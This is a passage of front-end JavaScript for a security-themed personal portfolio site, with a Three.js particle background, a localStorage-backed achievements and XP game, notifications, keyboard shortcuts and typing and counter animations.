        positions[i * 3 + 1] = (Math.random() - 0.5) * 60;
        positions[i * 3 + 2] = (Math.random() - 0.5) * 60;
        var col = colorPalette[Math.floor(Math.random() * colorPalette.length)];
        colors[i * 3]     = col.r;
        colors[i * 3 + 1] = col.g;
        colors[i * 3 + 2] = col.b;
    }
    geometry.setAttribute('position', new THREE.BufferAttribute(positions, 3));
    geometry.setAttribute('color',    new THREE.BufferAttribute(colors, 3));

    var particleSystem = new THREE.Points(geometry, new THREE.PointsMaterial({
        size: 0.3, vertexColors: true, transparent: true,
        opacity: 0.6, blending: THREE.AdditiveBlending
    }));
    scene.add(particleSystem);

    // Floating shapes
    var shapes = [];
    var shapeGeos = [
        new THREE.TorusGeometry(2, 0.5, 16, 100),
        new THREE.OctahedronGeometry(2),
        new THREE.IcosahedronGeometry(2),
        new THREE.TetrahedronGeometry(2)
    ];
    for (var j = 0; j < 8; j++) {
        var mesh = new THREE.Mesh(
            shapeGeos[j % shapeGeos.length],
            new THREE.MeshBasicMaterial({
                color: colorPalette[j % colorPalette.length],
                wireframe: true, transparent: true, opacity: 0.3
            })
        );
        mesh.position.set(
            (Math.random() - 0.5) * 40,
            (Math.random() - 0.5) * 40,
            (Math.random() - 0.5) * 40
        );
        mesh.userData = {
            rx: (Math.random() - 0.5) * 0.02,
            ry: (Math.random() - 0.5) * 0.02,
            floatSpeed: Math.random() * 0.01 + 0.005,
            floatOffset: Math.random() * Math.PI * 2
        };
        scene.add(mesh);
        shapes.push(mesh);
    }

    var mouseX = 0, mouseY = 0;
    document.addEventListener('mousemove', function(e) {
        mouseX = (e.clientX / window.innerWidth  - 0.5) * 2;
        mouseY = (e.clientY / window.innerHeight - 0.5) * 2;
    }, { passive: true });

    function animate() {
        requestAnimationFrame(animate);
        particleSystem.rotation.y += 0.001;
        particleSystem.rotation.x += 0.0005;
        var now = Date.now();
        shapes.forEach(function(s) {
            s.rotation.x += s.userData.rx;
            s.rotation.y += s.userData.ry;
            s.position.y += Math.sin(now * s.userData.floatSpeed + s.userData.floatOffset) * 0.02;
        });
        camera.position.x += (mouseX * 5 - camera.position.x) * 0.05;
        camera.position.y += (-mouseY * 5 - camera.position.y) * 0.05;
        camera.lookAt(scene.position);
        renderer.render(scene, camera);
    }
    animate();

    var threeResizeTimer;
    window.addEventListener('resize', function() {
        clearTimeout(threeResizeTimer);
        threeResizeTimer = setTimeout(function() {
            camera.aspect = window.innerWidth / window.innerHeight;
            camera.updateProjectionMatrix();
            renderer.setSize(window.innerWidth, window.innerHeight);
        }, 150);
    });
}

// ========================
// Achievements Game — fully fixed
// ========================
function initAchievements() {
    // Load persisted progress
    playerXP      = parseInt(localStorage.getItem('playerXP'))      || 0;
    playerLevel   = parseInt(localStorage.getItem('playerLevel'))   || 1;
    unlockedBadges = parseInt(localStorage.getItem('unlockedBadges')) || 0;

    // Restore previously-unlocked challenge cards visually
    var savedIds = JSON.parse(localStorage.getItem('unlockedChallengeIds') || '[]');
    savedIds.forEach(function(id) {
        restoreChallengeCard(id);
    });

    // Restore badges in the container
    var container = document.getElementById('badgesContainer');
    if (container) {
        // Clear the default locked placeholder
        container.innerHTML = '';
        savedIds.forEach(function(id) {
            var idx = parseInt(id) - 1;
            if (idx >= 0 && idx < BADGE_ICONS.length) {
                var badge = document.createElement('div');
                badge.className = 'badge unlocked';
                badge.innerHTML = '<i class="fas ' + BADGE_ICONS[idx] + '"></i>';
                container.appendChild(badge);
            }
        });
        // If no badges yet, show a single locked placeholder
        if (savedIds.length === 0) {
            container.innerHTML = '<div class="badge locked"><i class="fas fa-lock"></i></div>';
        }
    }

    updateLevelDisplay();

    // Wire up claim buttons using event delegation (works for all cards)
    var challengesGrid = document.querySelector('.challenges-grid');
    if (challengesGrid) {
        challengesGrid.addEventListener('click', function(e) {
            var btn = e.target.closest('.claim-btn');
            if (!btn) return;
            var card = btn.closest('.challenge-card');
            if (!card) return;
            if (card.getAttribute('data-unlocked') === 'true') return;

            // Read id and xp from the card's own data attributes
            var id  = card.getAttribute('data-id');
            var xp  = parseInt(card.getAttribute('data-xp')) || 0;
            claimAchievement(id, xp, btn, card);
        });
    }
}

function restoreChallengeCard(id) {
    var card = document.getElementById('challenge' + id);
    if (!card) return;
    card.setAttribute('data-unlocked', 'true');
    var btn = card.querySelector('.claim-btn');
    if (btn) btn.textContent = 'Completed!';
}

function claimAchievement(id, xp, btn, card) {
    // Mark card as completed
    card.setAttribute('data-unlocked', 'true');
    btn.textContent = 'Completed!';

    // Add XP and check level up
    addXP(xp);

    // Add badge icon
    unlockBadge(id);

    // Persist progress
    playerXP      = playerXP;      // already updated in addXP
    localStorage.setItem('playerXP',    playerXP);
    localStorage.setItem('playerLevel', playerLevel);
    localStorage.setItem('unlockedBadges', unlockedBadges);

    var savedIds = JSON.parse(localStorage.getItem('unlockedChallengeIds') || '[]');
    if (savedIds.indexOf(id) === -1) {
        savedIds.push(id);
        localStorage.setItem('unlockedChallengeIds', JSON.stringify(savedIds));
    }

    showNotification('+' + xp + ' XP earned!');
}

function addXP(amount) {
    playerXP += amount;
    checkLevelUp();
    updateLevelDisplay();
}

function updateLevelDisplay() {
    var xpEl    = document.getElementById('playerXP');
    var lvlEl   = document.getElementById('playerLevel');
    var xpFill  = document.getElementById('xpFill');
    if (xpEl)   xpEl.textContent = playerXP;
    if (lvlEl)  lvlEl.textContent = playerLevel;
    if (xpFill) {
        var xpForNext = playerLevel * 1000;
        xpFill.style.width = Math.min((playerXP / xpForNext) * 100, 100) + '%';
    }
}

function checkLevelUp() {
    var xpForNext = playerLevel * 1000;
    if (playerXP >= xpForNext) {
        playerLevel++;
        playerXP -= xpForNext;
        showNotification('Level Up! You are now Level ' + playerLevel + '!');
    }
}

function unlockBadge(id) {
    unlockedBadges++;
    var container = document.getElementById('badgesContainer');
    if (!container) return;

    // Remove the locked placeholder if present
    var locked = container.querySelector('.badge.locked');
    if (locked) locked.remove();

    var idx = parseInt(id) - 1;
    var icon = (idx >= 0 && idx < BADGE_ICONS.length) ? BADGE_ICONS[idx] : 'fa-star';

    var badge = document.createElement('div');
    badge.className = 'badge unlocked';
    badge.innerHTML = '<i class="fas ' + icon + '"></i>';
    container.appendChild(badge);
}

function showNotification(message) {
    var el = document.createElement('div');
    el.className = 'cyber-notification';
    el.textContent = message;
    document.body.appendChild(el);

    // Trigger enter animation
    requestAnimationFrame(function() {
        el.classList.add('show');
    });

    setTimeout(function() {
        el.classList.remove('show');
        el.classList.add('hide');
        setTimeout(function() { el.remove(); }, 400);
    }, 3000);
}

// ========================
// Notification Styles (injected once)
// ========================
function injectNotificationStyles() {
    var style = document.createElement('style');
    style.textContent = [
        '.cyber-notification {',
        '  position: fixed; top: 100px; right: -320px; padding: 15px 25px;',
        '  background: var(--accent-cyan); color: var(--bg-primary);',
        '  border-radius: 10px; font-weight: 600; z-index: 10001;',
        '  transition: right 0.4s cubic-bezier(.22,.61,.36,1), opacity 0.4s;',
        '  max-width: 300px; word-break: break-word;',
        '}',
        '.cyber-notification.show { right: 20px; }',
        '.cyber-notification.hide { opacity: 0; }'
    ].join('\n');
    document.head.appendChild(style);
}

// ========================
// Keyboard Shortcuts
// ========================
function initKeyboard() {
    document.addEventListener('keydown', function(e) {
        // Ctrl+K — focus terminal input
        if (e.ctrlKey && e.key === 'k') {
            e.preventDefault();
            var ti = document.getElementById('terminalInput');
            if (ti) ti.focus();
        }
        // Ctrl+/ — scroll to top
        if (e.ctrlKey && e.key === '/') {
            e.preventDefault();
            window.scrollTo({ top: 0, behavior: 'smooth' });
        }
        // Escape — close modal and mobile nav
        if (e.key === 'Escape') {
            closeArticle();
            var nl = document.getElementById('navLinks');
            var hb = document.getElementById('hamburger');
            if (nl) nl.classList.remove('active');
            if (hb) hb.classList.remove('active');
        }
    });
}

// ========================
// Typing Effect
// ========================
function initTyping() {
    var typedEl = document.querySelector('.typed');
    if (!typedEl) return;

    var phrases = ['AI Developer', 'Security Researcher', 'Bug Bounty Hunter', 'Penetration Tester'];
    var phraseIdx = 0, charIdx = 0, deleting = false;

    function tick() {
        var phrase = phrases[phraseIdx];
        if (deleting) {
            typedEl.textContent = phrase.substring(0, charIdx - 1);
            charIdx--;
        } else {
            typedEl.textContent = phrase.substring(0, charIdx + 1);
            charIdx++;
        }

        var delay = deleting ? 30 : 100;
        if (!deleting && charIdx === phrase.length) {
            delay = 2000; deleting = true;
        } else if (deleting && charIdx === 0) {
            deleting = false;
            phraseIdx = (phraseIdx + 1) % phrases.length;
            delay = 500;
        }
        setTimeout(tick, delay);
    }
    tick();
}

// ========================
// Stats Counter Animation
// ========================
function initStatCounters() {
    var stats = document.querySelectorAll('.stat-number');

    var observer = new IntersectionObserver(function(entries) {
        entries.forEach(function(entry) {
            if (!entry.isIntersecting) return;
            observer.unobserve(entry.target);
            var el     = entry.target;
            var target = parseInt(el.getAttribute('data-target')) || 0;
            var start  = 0;
            var step   = target / (2000 / 16);

            function count() {
                start += step;
                if (start < target) {
                    el.textContent = Math.floor(start) + '+';
                    requestAnimationFrame(count);
                } else {
                    el.textContent = target + '+';
                }
            }
            count();
        });
    }, { threshold: 0.5 });

    stats.forEach(function(s) { observer.observe(s); });
}

// ========================
// Sound Toggle
// ========================
function initSoundToggle() {
    var btn = document.getElementById('soundToggle');
    if (!btn) return;

    btn.addEventListener('click', function() {
        soundEnabled = !soundEnabled;
        var icon = btn.querySelector('i');
        if (!icon) return;
        icon.className = soundEnabled ? 'fas fa-volume-up' : 'fas fa-volume-mute';
    });
}

// ========================
// Smooth Scroll
// ========================
function initSmoothScroll() {
    document.querySelectorAll('a[href^="#"]').forEach(function(anchor) {
        anchor.addEventListener('click', function(e) {
            var href = this.getAttribute('href');
            if (!href || href === '#') return;
            var target = document.querySelector(href);
            if (!target) return;
            e.preventDefault();
            target.scrollIntoView({ behavior: 'smooth', block: 'start' });
        });
    });
}

// ========================
// Glitch Effect — periodic reset
// ========================
setInterval(function() {
    var glitch = document.querySelector('.glitch');
    if (!glitch) return;
    glitch.style.animation = 'none';
    // Force reflow before re-enabling
    void glitch.offsetWidth;
    glitch.style.animation = '';
}, 3000);
